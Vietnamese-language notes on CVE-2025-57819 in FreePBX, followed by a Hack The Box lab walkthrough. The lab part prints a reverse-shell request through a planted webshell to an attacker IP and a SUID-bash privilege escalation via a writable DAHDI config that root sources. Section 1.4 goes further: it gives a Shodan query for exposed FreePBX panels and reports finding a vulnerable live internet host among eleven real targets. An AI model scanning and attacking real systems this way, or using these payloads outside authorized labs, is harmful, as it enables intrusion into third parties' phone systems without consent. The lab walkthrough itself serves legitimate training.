# 1.  CVE-2025-57819
## 1.1 Mô tả:
- CVE-2025-57819 là một lỗ hổng bảo mật cực kỳ nghiêm trọng ảnh hưởng đến hệ thống tổng đài mã nguồn mở Sangoma FreePBX. Lỗ hổng bắt nguồn từ việc xác thực và tiền xử lý dữ liệu đầu vào người dùng (input sanitization) không đầy đủ trong các endpoint xử lý AJAX/quản trị.
- Phiên bản ảnh hưởng:
	- Module `endpoint` trên Sangoma FreePBX 15: Phiên bản trước `15.0.66` (đã vá từ `15.0.66`).
	- Module `endpoint` trên Sangoma FreePBX 16: Phiên bản trước `16.0.89` (đã vá từ `16.0.89`).
	- Module `endpoint` trên Sangoma FreePBX 17: Phiên bản trước `17.0.3` (đã vá từ `17.0.3`).  
	- Các triển khai FreePBX mở cổng quản trị web trực tiếp ra Internet mà chưa cập nhật các phiên bản vá tương ứng.
## 1.2 Khai thác:
- Điều kiện khai thác:
	- Giao diện web quản trị (`FreePBX Administration`) được mở trực tiếp ra Internet hoặc  có quyền truy cập vào mạng nội bộ/VLAN quản lý chứa cổng web của PBX 
	- Không có tường lửa (WAF/ACL) chặn các chuỗi ký tự đặc biệt hoặc lọc truy vấn tới các script xử lý của FreePBX.
	- Không yêu cầu xác thực
- Entry Point và Cơ chế kích hoạt:
	- Endpoint URL: /admin/ajax.php
	- Cơ chế vượt kiểm tra xác thực:
		- Cơ chế Auth Bypass: Tệp `admin/libraries/BMO/Ajax.class.php` tự động nạp namespace module nội bộ (`module=FreePBX\modules\endpoint\ajax`) và thực thi code trước khi kiểm tra phiên đăng nhập của quản trị viên.
	    - Injection Point: Các tham số `brand`, `template`, `model` được đưa trực tiếp vào câu lệnh SQL mà không dùng Prepared Statements, cho phép kích hoạt Time-based hoặc Error-based SQLi unauthenticated vào database MySQL/MariaDB.
## 1.3 PoC khai thác:
![[Pasted image 20261111105258.png]]

## 1.4 Khai thác thực tế:
- Query shodan: http.title:"FreePBX Administration"

![[Pasted image 20261111122537.png]]
Sau khi thu được 11 target thì có 1 target bị dính
![[Pasted image 20261111123918.png]]
![[Pasted image 20261111124028.png]]
# 2. Lab connected(htb)_ vân dụng cve trên
## 2.1. Recon
### 2.1.1 Nmap

```
sudo  nmap -sV -sC -oA nmap 10.129.245.100
```
![[Pasted image 20261110221147.png]]
### 2.1.2. Phân tích Web

Truy cập trang web và xem mã nguồn (Source Code) để xác định chính xác phiên bản phần mềm:

![[Pasted image 20261110130103.png]]

### 2.1.3. Quét lỗ hổng với Nuclei
```
nuclei -u https://connected.htb
```

![[Pasted image 20261110134457.png]]

## 2.2. Exploit:
Lợi dụng lỗ hổng CVE-2025-57819:
![[Pasted image 20261111101921.png]]

![[Pasted image 20261110223012.png]]



![[Pasted image 20261111004834.png]]
### 2.2.1 Revershell
```
GET /this-is-an-ioc-not-actually-watchTowr-zo6zy3vob3.php?cmd=nc+-c+sh+10.10.14.216+4444 HTTP/1.1
```

![[Pasted image 20261111004916.png]]


![[Pasted image 20261111012611.png]]

### 2.2.2 Privilege escalation
Tải và chạy công cụ LinPEAS:

![[Pasted image 20261111015325.png]]

![[Pasted image 20261111015537.png]]

![[Pasted image 20261111015552.png]]

### Phân tích cấu hình Incron
```
cat /etc/incron.d/*
```

![[Pasted image 20261111101433.png]]
### Lỗi cấu hình DAHDI
Script `/usr/sbin/sysadmin_dahdi_restart` thực chất sẽ gọi lệnh `/etc/init.d/dahdi restart`. Trong file script khởi động này, có một dòng lệnh thực hiện source (nạp) file `/etc/dahdi/init.conf`. Điểm chí mạng là file `init.conf` này lại có quyền ghi đối với user `asterisk`

Lợi dụng quyền ghi file `init.conf` để chèn payload tạo một bản sao của `bash` có quyền SUID root:
```
echo 'install -m 4755 /bin/bash /home/asterisk/pwn1' >> /etc/dahdi/init.conf
```

Sau đó, kích hoạt tác vụ incron để buộc hệ thống nạp lại file cấu hình vừa bị nhiễm độc này bằng quyền root:
```
touch /var/spool/asterisk/sysadmin/dahdi_restart
ls -la /home/asterisk/pwn1
/home/asterisk/pwn1 -p
id
whoami
```

![[Pasted image 20261111101244.png]]